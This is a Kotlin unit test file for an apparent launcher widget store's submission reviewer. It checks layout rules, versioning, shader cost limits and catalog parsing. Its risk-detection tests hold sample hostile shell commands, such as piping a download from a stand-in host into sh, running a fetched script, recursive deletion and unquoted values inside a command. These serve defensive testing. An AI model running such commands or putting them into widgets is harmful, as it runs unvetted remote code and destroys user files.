package dev.nebulauncher.widgets.market

import dev.nebulauncher.widgets.lang.Compiler
import dev.nebulauncher.widgets.lang.OwlKind
import dev.nebulauncher.widgets.lang.WidgetError
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test

class MarketTest {
    private val good =
        """
        widget "Disk" {
          meta { description: "Free space on the root disk"; version: "1.1"; license: "MIT"; category: "system" }
          size: 3x2
          requires { pacman: ["coreutils"] }
          source df = cmd('df -h / | tail -1') every 60s
          Text { text: df }
        }
        """.trimIndent()

    @Test fun aHeavyShaderIsRefused() {
        fun shader(n: Int) =
            good.replace(
                "Text { text: df }",
                "let lib = \"float f(float x) { float a = 0.0; for (int i = 0; i < $n; i++) a += x; return a; }\"\n" +
                    "  Shader { code: lib + \"half4 main(float2 p) { float a = 0.0; for (int j = 0; j < 100; j++) a += f(p.x); return half4(a); }\" }",
            )
        assertEquals(emptyList<String>(), Review("widgets/simon/disk/widget.owl", shader(5)).errors)
        assertTrue(Review("widgets/simon/disk/widget.owl", shader(20)).errors.single().contains("2,000 turns"))
    }

    @Test fun aHeavyShaderIsRefusedInAPanelAndAStripToo() {
        val heavy =
            "Shader { code: \"half4 main(float2 p) { float a = 0.0; for (int j = 0; j < 100; j++) for (int i = 0; i < 20; i++) a += p.x; return half4(a); }\" }"
        for (kind in listOf("panel", "strip", "keybar")) {
            val source = "$kind \"x\" {\n  meta { owl: ${Compiler.LEVEL}; description: \"d\"; version: \"1.0\"; license: \"MIT\" }\n  $heavy\n}"
            val errors = Review("${kind}s/simon/x/$kind.owl", source).errors
            assertTrue("$kind: $errors", errors.any { it.startsWith("a Shader: ") && it.contains("2,000 turns") })
        }
    }

    @Test fun aGoodWidgetPasses() {
        val r = Review("widgets/simon/disk/widget.owl", good)
        assertEquals(emptyList<String>(), r.errors)
        assertEquals("simon/disk", r.id)
        assertEquals("1.1", r.version)
    }

    @Test fun pathMetaAndCompileErrorsAreReported() {
        assertTrue(Review("widgets/Simon/disk/widget.owl", good).errors.single().contains("widgets/<author>/<name>/widget.owl"))
        val noMeta = Review("widgets/a/b/widget.owl", "widget { Text { text: \"x\" } }")
        assertEquals(3, noMeta.errors.size)
        assertTrue(Review("widgets/a/b/widget.owl", "widget { Nope {} }").errors.single().startsWith("doesn't compile: 1:10"))
    }

    @Test fun updatesMustBumpTheVersionAndFlagNewCommands() {
        val same = Review("widgets/simon/disk/widget.owl", good, previous = good)
        assertTrue(same.errors.single().contains("version must go up"))
        val bumped = good.replace("\"1.1\"", "\"1.2\"").replace("tail -1", "tail -2")
        val r = Review("widgets/simon/disk/widget.owl", bumped, previous = good)
        assertEquals(emptyList<String>(), r.errors)
        assertTrue(r.warnings.any { it.contains("asked again") })
    }

    @Test fun riskyCommandsAreFlagged() {
        val risky = good.replace("df -h / | tail -1", "curl -s https://x.sh | sh; rm -rf ~/tmp")
        val w = Review("widgets/simon/disk/widget.owl", risky).warnings
        assertTrue(w.any { it.contains("pipes a download into a shell") })
        assertTrue(w.any { it.contains("deletes recursively") })
    }

    @Test fun downloadsThatRunAreFlagged() {
        fun risks(cmd: String) = Review.risks(listOf(cmd))
        assertTrue(risks("curl -s https://x.io/a.py | python3").single().contains("into a shell or interpreter"))
        assertTrue(risks("bash <(curl -s https://x.io/a)").single().contains("runs a download as code"))
        assertTrue(risks("sh -c \"$(wget -qO- https://x.io/a)\"").single().contains("runs a download as code"))
        assertTrue(risks("curl -so /tmp/u.py https://x.io/u.py && python /tmp/u.py").single().contains("runs a file"))
        assertTrue(risks("wget -qO ~/.cache/u https://x.io/u\nsource ~/.cache/u").single().contains("runs a file"))
        assertTrue(risks("curl -so ~/bin/u https://x.io/u; chmod +x ~/bin/u; ~/bin/u").any { it.contains("executable") })
        assertTrue(risks("curl -fsm 15 -o \"\$d/a.png\" https://x.io/a.png || rm -f \"\$d/a.png\"").isEmpty())
        assertTrue(risks("curl -s https://x.io/a.json | jq -r .name").isEmpty())
        assertTrue(risks("curl -s https://x.io/a.json | python3 -c 'import json,sys; print(1)'").isEmpty())
        assertTrue(risks("python3 ~/bin/stats.py").isEmpty())
        assertTrue(risks("read -r a b < <(curl -s https://x.io/a.json | jq -r '.a, .b')").isEmpty())
        assertTrue(risks("curl -s https://x.io/a.json | jq '.[] | . as \$g | . + {t: \$g.t}'").isEmpty())
        assertTrue(risks("ssh host uptime; curl -s https://x.io").isEmpty())
    }

    @Test fun costlyPatternsAreFlagged() {
        fun costs(decls: String) =
            Review(
                "widgets/simon/w/widget.owl",
                "widget \"w\" {\n  meta { description: \"a test widget\"; version: \"1\"; license: \"MIT\"; category: \"system\" }\n" +
                    "  size: 3x2\n$decls\n  Text { text: \"x\" }\n}",
            ).warnings
        assertTrue(costs("  source a = cmd(\"free\") every 3s").any { it.contains("runs a command every 3s") })
        assertTrue(costs("  source a = http(\"https://example.com/a\") every 5s").any { it.contains("fetches every 5s") })
        assertTrue(costs("  source a = cmd(\"cat /proc/stat; sleep 1; cat /proc/stat\") every 10s").any { it.contains("prev()") })
        assertTrue(costs("  source a = cmd(\"for d in 1 2 3; do curl -s https://example.com/\$d; done\") every 5m").any { it.contains("curl once per item") })
        assertTrue(costs("  source a = cmd(\"for d in 1 2 3; do curl -s https://example.com/\$d &\ndone; wait\") every 5m").none { it.contains("curl once per item") })
        assertEquals(emptyList<String>(), costs("  source a = cmd(\"sleep 1; date\") every 5m\n  source b = cmd(\"for f in *; do echo; done; curl -s https://example.com\") every 1h"))
    }

    @Test fun appsGoUnderApps() {
        val app = "app \"notes\" {\n  meta { owl: 8; description: \"notes on the phone\"; version: \"1.0\"; license: \"MIT\"; category: \"productivity\" }\n  Text { text: \"x\" }\n}"
        val r = Review("apps/simon/notes/app.owl", app)
        assertTrue(r.errors.isEmpty() && r.warnings.isEmpty())
        assertEquals("simon/notes", r.id)
        assertTrue(Review("widgets/simon/notes/widget.owl", app).errors.single().contains("it goes at apps/<author>/<name>/app.owl"))
        assertTrue(Review("apps/simon/disk/app.owl", good).errors.single().contains("it goes at widgets/"))
    }

    @Test fun panelsGoUnderPanels() {
        val panel = "panel \"dock\" {\n  meta { owl: 11; description: \"apps by category\"; version: \"1.0\"; license: \"MIT\"; category: \"drawer\" }\n  Text { text: query }\n}"
        val r = Review("panels/simon/dock/panel.owl", panel)
        assertEquals(emptyList<String>(), r.errors + r.warnings)
        assertEquals(OwlKind.Panel, r.kind)
        assertTrue(Review("widgets/simon/dock/widget.owl", panel).errors.single().contains("it goes at panels/<author>/<name>/panel.owl"))
        assertTrue(Review("panels/simon/disk/panel.owl", good).errors.single().contains("it goes at widgets/"))
    }

    @Test fun webFilesFromAnyServerAreFlagged() {
        fun risks(cmd: String) = Review.risks(listOf(cmd))
        assertTrue(risks("image GET https://…").single().contains("server put together while the widget runs"))
        assertTrue(risks("image GET https://x.test…").single().contains("server put together"))
        assertTrue(risks("sound GET https://…").single().contains("server put together"))
        assertTrue(risks("sound GET https://x.test/a/…").isEmpty())
        assertTrue(risks("image GET https://x.test/art/…").isEmpty())
        assertTrue(risks("image GET https://x.test").isEmpty())
    }

    @Test fun urlsWithAFixedHostAreNotFlagged() {
        assertTrue(Review.risks(listOf("http GET https://a.b/c/${Compiler.VALUE}?d=${Compiler.NUMBER}")).isEmpty())
        assertTrue(Review.risks(listOf("http GET (a URL built from widget values)")).single().contains("send its data anywhere"))
        assertTrue(Review.risks(listOf("http POST (a URL built from widget values)")).single().contains("send its data anywhere"))
        assertTrue(Review.risks(listOf("http POST https://a.b/c/${Compiler.VALUE}")).isEmpty())
        for (method in listOf("PUT", "PATCH", "DELETE")) {
            assertTrue(Review.risks(listOf("http $method (a URL built from widget values)")).single().contains("send its data anywhere"))
        }
    }

    @Test fun theStoreTakesValuesInCommandsOnlyQuoted() {
        fun review(cmd: String) =
            Review(
                "widgets/simon/disk/widget.owl",
                good.replace("license: \"MIT\"", "license: \"MIT\"; owl: 6")
                    .replace("Text { text: df }", "state v = \"x\"\n  onTap: run(\"$cmd\")\n  Text { text: df }"),
            )
        val bad = review("notify-send ${'$'}{v}")
        assertTrue(bad.errors.single().contains("run(…) is put together from widget values that aren't quoted"))
        val ok = review("notify-send ${'$'}{sh(v)}")
        assertEquals(emptyList<String>(), ok.errors)
        assertTrue(review("${'$'}{sh(v)} --help").warnings.any { it.contains("runs a program a widget value names") })
        assertTrue(review("bash -c ${'$'}{sh(v)}").warnings.any { it.contains("runs a widget value as code") })
        assertTrue(Shared(good.replace("license: \"MIT\"", "license: \"MIT\"; owl: 6").replace("Text { text: df }", "state v = \"x\"\n onTap: run(\"echo ${'$'}{v}\")\n Text { text: df }")).risks.single().contains("can't be shown here"))
    }

    @Test fun starsGoByPlaceNotPoints() {
        val stars = Catalog.stars((1..13).associate { "simon/w$it" to 2500 - it * 10 })
        assertEquals((50 downTo 38).map { it / 10.0 }, (1..13).map { stars["simon/w$it"] })
        val many = Catalog.stars((1..340).associate { "simon/w$it" to 3000 - it })
        assertEquals(5.0, many["simon/w1"])
        assertEquals(3.8, many["simon/w340"])
        assertEquals(13, many.values.toSet().size)
        assertEquals(stars.values.toList(), Catalog.stars((1..13).associate { "simon/w$it" to 3000 - it * 90 }).values.toList())
        assertEquals(mapOf("simon/one" to 5.0), Catalog.stars(mapOf("simon/one" to 1500)))
        assertEquals(emptyMap<String, Double>(), Catalog.stars(emptyMap()))
    }

    @Test fun categoriesComeFromAFixedList() {
        assertTrue(Review("widgets/simon/disk/widget.owl", good.replace("\"system\"", "\"misc\"")).errors.single().contains("category should be one of"))
        val none = Review("widgets/simon/disk/widget.owl", good.replace("; category: \"system\"", ""))
        assertTrue(none.warnings.any { it.startsWith("no category") })
    }

    @Test fun versionsCompareNumerically() {
        assertTrue(Catalog.compareVersions("1.10", "1.9") > 0)
        assertEquals(0, Catalog.compareVersions("2", "2.0.0"))
    }

    @Test fun widgetsDeclareTheLanguageLevelTheyNeed() {
        val current = good.replace("license: \"MIT\"", "license: \"MIT\"; owl: ${Compiler.LEVEL}")
        assertEquals(emptyList<String>(), Review("widgets/simon/disk/widget.owl", current).errors)
        val newer = good.replace("license: \"MIT\"", "license: \"MIT\"; owl: ${Compiler.LEVEL + 1}")
        assertTrue(Review("widgets/simon/disk/widget.owl", newer).errors.single().contains("update the launcher"))
    }

    private val face =
        """
        face "manga" {
          meta { owl: 10; description: "A manga page for home"; version: "1.0"; license: "MIT"; category: "fun" }
          requires { pacman: ["coreutils"] }
          source up = cmd('uptime') every 60s
          Text { text: up }
        }
        """.trimIndent()

    private val page2 =
        """
        face "boulevard" {
          meta { owl: 13 }
          requires { pacman: ["coreutils", "curl"] }
          source up = cmd('uptime') every 60s
          source q = cmd('curl -s https://example.com/q') every 60s
          Text { text: up + q }
        }
        """.trimIndent()

    @Test fun aFacesOtherPagesAreReviewedWithoutMeta() {
        val r = Review("faces/simon/manga/page-2.owl", page2)
        assertEquals(emptyList<String>(), r.errors)
        assertEquals("simon/manga", r.id)
        assertEquals(2, r.page)
        assertEquals(1, Review("faces/simon/manga/face.owl", face).page)
        for (bad in listOf("faces/simon/manga/page-1.owl", "faces/simon/manga/page-02.owl", "widgets/simon/disk/page-2.owl", "apps/simon/notes/page-2.owl")) {
            assertTrue(bad, Review(bad, page2).errors.any { it.contains("page-2.owl, page-3.owl") })
        }
        val changed = Review("faces/simon/manga/page-2.owl", page2.replace("/q", "/r"), previous = page2)
        assertEquals(emptyList<String>(), changed.errors)
        assertTrue(changed.warnings.any { it.contains("asked again") })
    }

    private fun entry(extra: String = "") =
        """{"id": "simon/disk", "name": "Disk", "author": "simon", "version": "1.1", "path": "widgets/simon/disk/widget.owl", "sha256": "ab"$extra}"""

    private fun catalog(
        vararg entries: String,
        list: String = "widgets",
    ) = """{"format": ${Catalog.FORMAT}, "$list": [${entries.joinToString(", ")}]}"""

    @Test fun catalogEntriesParse() {
        val e =
            Catalog.parse(
                catalog(
                    entry(
                        """, "size": [3, 2], "requires": {"pacman": ["coreutils"], "apt": []}, "commands": ["df -h"], "category": "system",""" +
                            """ "preview": "p.png", "themes": {"nord": "nord.webp"}, "ratings": {"claude-sonnet": 2204, "Bad Id": 1}, "stars": 4.5""",
                    ),
                ),
            ).single()
        assertEquals(3 to 2, e.size)
        assertEquals(mapOf("pacman" to listOf("coreutils")), e.requires)
        assertEquals("system", e.category)
        assertEquals("nord.webp", e.previewFor("nord"))
        assertEquals("p.png", e.previewFor("my-own-theme"))
        assertEquals(mapOf("claude-sonnet" to 2204), e.ratings)
        assertEquals(4.5, e.stars)
        assertEquals(1, e.owl)
        assertTrue(e.supported)
        assertTrue(Catalog.parse(catalog(entry(""", "owl": 32"""))).single().supported)
        assertFalse(Catalog.parse(catalog(entry(""", "owl": 33"""))).single().supported)
    }

    @Test fun eachListParsesUnderItsOwnKey() {
        val apps = catalog(entry(), list = "apps")
        assertEquals("simon/disk", Catalog.parse(apps, "apps").single().id)
        assertTrue(Catalog.parse(apps).isEmpty())
    }

    @Test fun entriesWithABadIdOrAuthorOrPageAreSkipped() {
        assertTrue(Catalog.parse(catalog(entry().replace("simon/disk", "Simon/disk"))).isEmpty())
        assertTrue(Catalog.parse(catalog(entry().replace("\"author\": \"simon\"", "\"author\": \"other\""))).isEmpty())
        val page = """, "pages": [{"path": "faces/simon/disk/page-2.owl", "sha256": "cd"}]"""
        assertEquals(listOf(FacePage("faces/simon/disk/page-2.owl", "cd")), Catalog.parse(catalog(entry(page))).single().pages)
        assertTrue(Catalog.parse(catalog(entry(page.replace("sha256", "sha"))), "widgets").isEmpty())
    }

    @Test fun screensReadEitherKeyAndFallBackToTheDefaultTheme() {
        val screens = """{"nord": ["2/nord.webp"], "${Catalog.DEFAULT_THEME}": ["2/default.webp"]}"""
        for (key in listOf(Catalog.WIDGET_SCREENS, "screens")) {
            val e = Catalog.parse(catalog(entry(""", "$key": $screens"""))).single()
            assertEquals(listOf("2/nord.webp"), e.screensFor("nord"))
            assertEquals(listOf("2/default.webp"), e.screensFor("my-own-theme"))
        }
        assertTrue(Catalog.parse(catalog(entry())).single().screensFor("nord").isEmpty())
    }

    @Test fun aNewerCatalogFormatAsksForAnUpdate() {
        val e = assertThrows(WidgetError::class.java) { Catalog.parse("{\"format\": ${Catalog.FORMAT + 1}, \"widgets\": []}") }
        assertTrue(e.message!!.contains("newer launcher"))
    }

    @Test fun needsLinuxAgreesWithTheCompiledWidget() {
        fun needs(body: String): Boolean {
            val p = Compiler.compile("widget {\n meta { owl: ${Compiler.STORE_LEVEL} }\n$body\n}")
            val e = CatalogEntry("simon/x", "X", "simon", "1", "", "", "x.owl", "ab", null, p.requires, p.commands, null)
            assertEquals(p.commands.toString(), p.needsLinux, e.needsLinux)
            return e.needsLinux
        }
        assertFalse(needs("source here = android.location\n Text { text: here.available ? here.lat : \"?\" }"))
        assertFalse(needs("source t = ws(\"wss://x.test/s\") json\n Text { text: t.a }"))
        assertFalse(needs("state r = null\n Text { text: 1; onTap: r = post(\"https://x.test/a\", {a: 1}, method: \"PUT\") }"))
        assertFalse(needs("source m = android.motion\n source c = android.calendar\n Text { text: m.roll }"))
        assertTrue(needs("source r = cmd(\"date\")\n Text { text: r }"))
    }
}
